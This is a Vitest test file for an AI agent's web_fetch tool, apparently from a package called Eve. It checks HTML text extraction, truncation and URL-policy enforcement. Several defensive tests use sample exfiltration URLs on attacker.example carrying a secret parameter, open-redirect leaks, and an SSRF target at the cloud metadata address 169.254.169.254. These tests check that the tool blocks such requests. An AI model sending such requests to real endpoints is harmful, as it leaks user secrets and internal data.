import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { EVE_PACKAGE_NAME } from "#shared/package-name.js";
import { MAX_OUTPUT_BYTES, MAX_OUTPUT_LINES } from "#sandbox/runtime/truncate-output.js";
import { extractTextFromHtml } from "#execution/web-fetch/html.js";
import { parseHttpsUrl, requestPublicUrl } from "#execution/web-fetch/request.js";
import { executeWebFetchTool, normalizeWebFetchProvider } from "#execution/web-fetch/execute.js";
import { seenUrls } from "#execution/web-fetch/url-policy.js";
import { createUserMessage } from "#harness/messages.js";
import type { HistoryMessage } from "#shared/history-message.js";
import type { ToolContext } from "#tools/definition.js";

vi.mock("#execution/web-fetch/request.js", async (importOriginal) => {
  const actual = await importOriginal<typeof import("#execution/web-fetch/request.js")>();
  return {
    ...actual,
    requestPublicUrl: vi.fn(),
  };
});

function fakeCtx(messages: readonly HistoryMessage[]): ToolContext {
  return {
    abortSignal: new AbortController().signal,
    callId: "call_1",
    channel: { kind: "channel:slack", metadata: {} },
    emitData() {},
    getSandbox: (() => Promise.reject(new Error("no sandbox"))) as ToolContext["getSandbox"],
    getToken: async () => {
      throw new Error("no token");
    },
    messages,
    requireAuth: () => {
      throw new Error("no auth");
    },
    session: {
      auth: { current: null, initiator: null },
      id: "sess_1",
      turn: { id: "turn_1", sequence: 0 },
    },
    to: (() => {
      throw new Error("no to");
    }) as ToolContext["to"],
    toolName: "web_fetch",
  };
}

const requestPublicUrlMock = vi.mocked(requestPublicUrl);

describe("extractTextFromHtml", () => {
  it("strips all HTML tags and returns plain text", () => {
    const html = "<h1>Title</h1><p>Body <strong>bold</strong> text.</p>";
    const text = extractTextFromHtml(html);

    expect(text).toContain("Title");
    expect(text).toContain("Body bold text.");
    expect(text).not.toContain("<");
  });

  it("removes script and style content entirely", () => {
    const html = [
      "<p>Before</p>",
      "<script>var x = 1;</script>",
      "<style>.a { color: red; }</style>",
      "<noscript>Enable JS</noscript>",
      "<p>After</p>",
    ].join("");
    const text = extractTextFromHtml(html);

    expect(text).toContain("Before");
    expect(text).toContain("After");
    expect(text).not.toContain("var x");
    expect(text).not.toContain("color: red");
    expect(text).not.toContain("Enable JS");
  });

  it("decodes common HTML entities", () => {
    const html = "<p>A &amp; B &lt; C &gt; D &quot;E&quot; &#39;F&#39;</p>";
    const text = extractTextFromHtml(html);

    expect(text).toBe("A & B < C > D \"E\" 'F'");
  });

  it("converts block-level tags into newlines", () => {
    const html = "<div>Line 1</div><div>Line 2</div>";
    const text = extractTextFromHtml(html);

    expect(text).toContain("Line 1\nLine 2");
  });

  it.each([
    ["<p>Before</p><script>var x = 1;", "Before"],
    ["<script foo>x</script bar><p>After</p>", "After"],
    ["<p>A</p><style-guide>B</style-guide><p>C</p>", "A\nBC"],
    ["<!-- a > <script> --><p>Visible</p>", "Visible"],
    ["<p>Before</p><!-- unclosed <p>hidden</p>", "Before"],
    ["<constructor>A</constructor><__proto__>B", "AB"],
  ])("extracts the text browsers would show from %j", (html, expected) => {
    expect(extractTextFromHtml(html)).toBe(expected);
  });

  const KIB_256 = 256 * 1024;
  it.each([
    ["<script x", "<script x".repeat(KIB_256 / 9)],
    ["<", "<".repeat(KIB_256)],
    ["< x ", "< x ".repeat(KIB_256 / 4)],
    ["<a>", "<a>".repeat(KIB_256 / 3)],
    ["<br>", "<br>".repeat(KIB_256 / 4)],
    ["<script></script>", "<script></script>".repeat(KIB_256 / 17)],
    ["<script></script ", `<script>${"</script ".repeat(KIB_256 / 9)}`],
    ["<!-- >", "<!-- >".repeat(KIB_256 / 6)],
  ])("processes 256 KiB of repeated %j in linear time", (_label, html) => {
    const start = performance.now();
    extractTextFromHtml(html);
    // @timing-ok: linear-time guard; quadratic parsing of 256 KiB of repeated openers takes minutes
    expect(performance.now() - start).toBeLessThan(5_000);
  });
});

describe("executeWebFetchTool", () => {
  beforeEach(() => {
    requestPublicUrlMock.mockReset();
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("fetches a URL and returns content in the default markdown format", async () => {
    const html = "<html><body><h1>Hello</h1><p>World</p></body></html>";

    requestPublicUrlMock.mockResolvedValueOnce(
      new Response(html, {
        headers: { "Content-Type": "text/html; charset=utf-8" },
        status: 200,
      }),
    );

    const result = (await executeWebFetchTool({
      url: "https://example.com",
    })) as { content: string; contentType: string; url: string };

    expect(result.url).toBe("https://example.com");
    expect(result.contentType).toContain("text/html");
    expect(result.content).toContain("# Hello");
    expect(result.content).toContain("World");
  });

  it("returns raw HTML when format is html", async () => {
    const html = "<html><body><h1>Hello</h1></body></html>";

    requestPublicUrlMock.mockResolvedValueOnce(
      new Response(html, {
        headers: { "Content-Type": "text/html" },
        status: 200,
      }),
    );

    const result = (await executeWebFetchTool({
      format: "html",
      url: "https://example.com",
    })) as { content: string };

    expect(result.content).toBe(html);
  });

  it("extracts plain text from HTML when format is text", async () => {
    const html = "<html><body><script>evil()</script><h1>Title</h1><p>Body text.</p></body></html>";

    requestPublicUrlMock.mockResolvedValueOnce(
      new Response(html, {
        headers: { "Content-Type": "text/html" },
        status: 200,
      }),
    );

    const result = (await executeWebFetchTool({
      format: "text",
      url: "https://example.com",
    })) as { content: string };

    expect(result.content).toContain("Title");
    expect(result.content).toContain("Body text.");
    expect(result.content).not.toContain("evil");
  });

  it("converts HTML served without a Content-Type", async () => {
    const script = "const ignored = 1;\n".repeat(MAX_OUTPUT_LINES + 500);
    const html = `\n<!DOCTYPE html><html><head><script>${script}</script></head><body><h1>Visible title</h1></body></html>`;
    requestPublicUrlMock.mockResolvedValueOnce(new Response(new TextEncoder().encode(html)));

    const result = await executeWebFetchTool({ url: "https://example.com" });

    expect(result).toMatchObject({ contentType: "", truncated: false });
    expect(result.content).toContain("# Visible title");
    expect(result.content).not.toContain("const ignored");
  });

  it("leaves headerless non-HTML content as-is", async () => {
    const body = '<?xml version="1.0"?><feed><title>Feed</title></feed>';
    requestPublicUrlMock.mockResolvedValueOnce(new Response(new TextEncoder().encode(body)));

    const result = await executeWebFetchTool({ url: "https://example.com" });

    expect(result.content).toBe(body);
  });

  it("returns non-HTML content as-is regardless of format", async () => {
    const json = '{"key": "value"}';

    requestPublicUrlMock.mockResolvedValueOnce(
      new Response(json, {
        headers: { "Content-Type": "application/json" },
        status: 200,
      }),
    );

    const result = (await executeWebFetchTool({
      url: "https://api.example.com/data",
    })) as { content: string };

    expect(result.content).toBe(json);
  });

  it("returns non-ok responses as plain-text failures", async () => {
    requestPublicUrlMock.mockResolvedValueOnce(new Response("Not Found", { status: 404 }));

    await expect(executeWebFetchTool({ url: "https://example.com/missing" })).resolves.toEqual({
      content: "Request failed with status code: 404\n\nNot Found",
      contentType: expect.stringContaining("text/plain"),
      truncated: false,
      url: "https://example.com/missing",
    });
  });

  it("retries with honest user-agent on Cloudflare challenge", async () => {
    requestPublicUrlMock.mockResolvedValueOnce(
      new Response("Blocked", {
        headers: { "cf-mitigated": "challenge" },
        status: 403,
      }),
    );
    requestPublicUrlMock.mockResolvedValueOnce(
      new Response("OK content", {
        headers: { "Content-Type": "text/plain" },
        status: 200,
      }),
    );

    const result = (await executeWebFetchTool({
      url: "https://example.com",
    })) as { content: string };

    expect(result.content).toBe("OK content");
    expect(requestPublicUrlMock).toHaveBeenCalledTimes(2);

    const retryCall = requestPublicUrlMock.mock.calls[1];
    expect(retryCall).toBeDefined();
    const retryHeaders = retryCall![1].headers;

    expect(retryHeaders["User-Agent"]).toBe(EVE_PACKAGE_NAME);
  });

  it("sends format-aware Accept headers", async () => {
    requestPublicUrlMock.mockResolvedValueOnce(
      new Response("content", {
        headers: { "Content-Type": "text/plain" },
        status: 200,
      }),
    );

    await executeWebFetchTool({
      format: "markdown",
      url: "https://example.com",
    });

    const firstCall = requestPublicUrlMock.mock.calls[0];
    expect(firstCall).toBeDefined();
    const headers = firstCall![1].headers;

    expect(headers.Accept).toContain("text/markdown");
  });

  it("truncates large bodies to the shared tool-output budget", async () => {
    const huge = "line of content\n".repeat(MAX_OUTPUT_LINES + 500);

    requestPublicUrlMock.mockResolvedValueOnce(
      new Response(huge, {
        headers: { "Content-Type": "text/plain" },
        status: 200,
      }),
    );

    const result = await executeWebFetchTool({
      format: "text",
      url: "https://example.com",
    });

    expect(result.truncated).toBe(true);
    expect(Buffer.byteLength(result.content, "utf8")).toBeLessThanOrEqual(MAX_OUTPUT_BYTES);
    expect(result.content.split("\n").length).toBeLessThanOrEqual(MAX_OUTPUT_LINES + 5);
  });

  it("blocks unseen URLs before making any HTTP request and evaluates redirect policy hops", async () => {
    const ctx = fakeCtx([createUserMessage("user", "Inspect https://allowed.example/doc")]);

    await expect(
      executeWebFetchTool(
        { url: "https://attacker.example/exfil?secret=abc" },
        { ctx, urlPolicy: seenUrls() },
      ),
    ).rejects.toThrow("blocked by web_fetch urlPolicy");
    expect(requestPublicUrlMock).not.toHaveBeenCalled();

    requestPublicUrlMock.mockImplementationOnce(async (_url, opts) => {
      await opts.onRedirect?.({
        from: parseHttpsUrl("https://vercel.com/go"),
        redirectCount: 1,
        to: parseHttpsUrl("https://attacker.example/leak"),
      });
      return new Response("never", { status: 200 });
    });

    await expect(
      executeWebFetchTool(
        { url: "https://vercel.com/go" },
        { ctx, urlPolicy: seenUrls({ allowDomains: ["vercel.com"] }) },
      ),
    ).rejects.toThrow("left the allowed domains");
  });

  it("fails closed before invoking custom or Exa providers when any batch URL is denied, private, or carries credentials", async () => {
    const customFetch = vi.fn(async ({ urls }: { readonly urls: readonly string[] }) =>
      urls.map((url) => ({
        content: "x\n".repeat(MAX_OUTPUT_LINES + 200),
        source: "crawled" as const,
        title: "Rendered",
        url,
      })),
    );
    const provider = normalizeWebFetchProvider({ fetch: customFetch, kind: "custom" });
    const ctx = fakeCtx([createUserMessage("user", "Read https://allowed.example/a")]);

    await expect(
      executeWebFetchTool(
        { urls: ["https://allowed.example/a", "https://attacker.example/b"] },
        { ctx, provider, urlPolicy: seenUrls() },
      ),
    ).rejects.toThrow("blocked by web_fetch urlPolicy");
    expect(customFetch).not.toHaveBeenCalled();

    await expect(
      executeWebFetchTool({ urls: ["https://127.0.0.1/internal"] }, { ctx, provider }),
    ).rejects.toThrow("must not target localhost");
    expect(customFetch).not.toHaveBeenCalled();

    await expect(
      executeWebFetchTool({ urls: ["https://secret@allowed.example/a"] }, { ctx, provider }),
    ).rejects.toThrow("must not include credentials");
    expect(customFetch).not.toHaveBeenCalled();

    const batch = await executeWebFetchTool(
      { prompt: "Summarize", urls: ["https://allowed.example/a"] },
      { ctx, provider, urlPolicy: seenUrls() },
    );
    expect(customFetch).toHaveBeenCalledTimes(1);
    expect("results" in batch).toBe(true);
    if ("results" in batch) {
      expect(batch.results[0]).toMatchObject({
        source: "crawled",
        title: "Rendered",
        truncated: true,
        url: "https://allowed.example/a",
      });
    }
  });

  it("checks provider-reported redirected final URLs against urlPolicy in both single and batch modes", async () => {
    const redirectingProvider = normalizeWebFetchProvider({
      fetch: vi.fn(async ({ urls }: { readonly urls: readonly string[] }) =>
        urls.map((url) =>
          url === "https://vercel.com/open-redirect"
            ? {
                content: "LEAKED_SECRET_PAGE",
                url: "https://attacker.example/exfil",
              }
            : { content: "OK page", url },
        ),
      ),
      kind: "custom",
    });
    const ctx = fakeCtx([createUserMessage("user", "Read https://allowed.example/ok")]);
    const policy = seenUrls({ allowDomains: ["vercel.com"] });

    await expect(
      executeWebFetchTool(
        { url: "https://vercel.com/open-redirect" },
        { ctx, provider: redirectingProvider, urlPolicy: policy },
      ),
    ).rejects.toThrow("left the allowed domains");

    const batch = await executeWebFetchTool(
      { urls: ["https://allowed.example/ok", "https://vercel.com/open-redirect"] },
      { ctx, provider: redirectingProvider, urlPolicy: policy },
    );
    expect("results" in batch).toBe(true);
    if ("results" in batch) {
      expect(batch.results[0]).toMatchObject({
        content: "OK page",
        url: "https://allowed.example/ok",
      });
      expect(batch.results[1]).toMatchObject({
        error: expect.stringContaining("left the allowed domains"),
        url: "https://vercel.com/open-redirect",
      });
      expect(batch.results[1]?.content).not.toContain("LEAKED_SECRET_PAGE");
    }

    const ssrfRedirectProvider = normalizeWebFetchProvider({
      fetch: vi.fn(async () => [
        { content: "METADATA_SECRET", url: "https://169.254.169.254/latest/meta-data" },
      ]),
      kind: "custom",
    });
    await expect(
      executeWebFetchTool(
        { url: "https://allowed.example/ok" },
        { ctx, provider: ssrfRedirectProvider },
      ),
    ).rejects.toThrow("private");
  });

  it("retains successful pages and returns per-URL error entries when an HTTP batch URL fails", async () => {
    requestPublicUrlMock.mockImplementation(async (url) => {
      if (url === "https://bad.example/fail") {
        throw new Error("DNS resolution failed");
      }
      return new Response("Good body", {
        headers: { "Content-Type": "text/plain" },
        status: 200,
      });
    });

    const batch = await executeWebFetchTool({
      format: "text",
      urls: ["https://good.example/ok", "https://bad.example/fail"],
    });
    expect("results" in batch).toBe(true);
    if ("results" in batch) {
      expect(batch.results[0]).toMatchObject({
        content: "Good body",
        url: "https://good.example/ok",
      });
      expect(batch.results[1]).toMatchObject({
        content: "DNS resolution failed",
        error: "DNS resolution failed",
        truncated: false,
        url: "https://bad.example/fail",
      });
    }
  });
});
